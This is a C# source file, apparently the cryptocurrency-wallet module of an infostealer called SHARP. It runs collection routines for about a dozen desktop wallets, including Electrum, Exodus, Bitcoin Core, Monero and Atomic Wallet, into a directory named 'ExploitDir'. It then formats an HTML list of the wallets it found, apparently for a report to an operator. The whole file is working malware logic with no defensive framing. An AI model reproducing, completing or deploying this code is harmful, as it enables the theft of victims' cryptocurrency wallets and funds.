using System;
using System.Threading.Tasks;

namespace SHARP
{
    class StartWallets
    {
        public static async Task Start()
        {
            string WorkDir = Help.ExploitDir;

            try
            {
                Armory.ArmoryStr(WorkDir);
                AtomicWallet.AtomicStr(WorkDir);
                BitcoinCore.BCStr(WorkDir);
                Bytecoin.BCNcoinStr(WorkDir);
                DashCore.DSHcoinStr(WorkDir);
                Electrum.EleStr(WorkDir);
                Ethereum.EcoinStr(WorkDir);
                LitecoinCore.LitecStr(WorkDir);
                Monero.XMRcoinStr(WorkDir);
                Exodus.ExodusStr(WorkDir);
                Zcash.ZecwalletStr(WorkDir);
                Jaxx.JaxxStr(WorkDir);
            }
            catch(Exception e)
            {
                Console.WriteLine(e + "кошельки :(" );
            }
        }


        public static string getAllWallets() 
        {
            string itogString = "";

            if (Counting.armory > 0)itogString += "<b>Armory</b> ,";
            if (Counting.atomicwallet > 0)itogString += "<b>AtomicWallet</b> ,";
            if (Counting.bitcoincore > 0) itogString += "<b>BitcoinCore</b> ,";
            if (Counting.bytecoin > 0) itogString += "<b>Bytecoin</b> ,";
            if (Counting.dashcore > 0) itogString += "<b>DashCore</b> ,";
            if (Counting.electrum > 0) itogString += "<b>Electrum</b> ,";
            if (Counting.etherium > 0) itogString += "<b>Etherium</b> ,";
            if (Counting.exodus > 0) itogString += "<b>Exodus</b> ,";
            if (Counting.jaxx > 0) itogString += "<b>Jaxx</b> ,";
            if (Counting.litecoincore > 0) itogString += "<b>LitecoinCore</b> ,";
            if (Counting.monero > 0) itogString += "<b>Monero</b> ,";
            if (Counting.zcash > 0) itogString += "<b>Zcash</b> ,";

            return itogString.Substring(0, itogString.Length - 2);
        }
    }
}
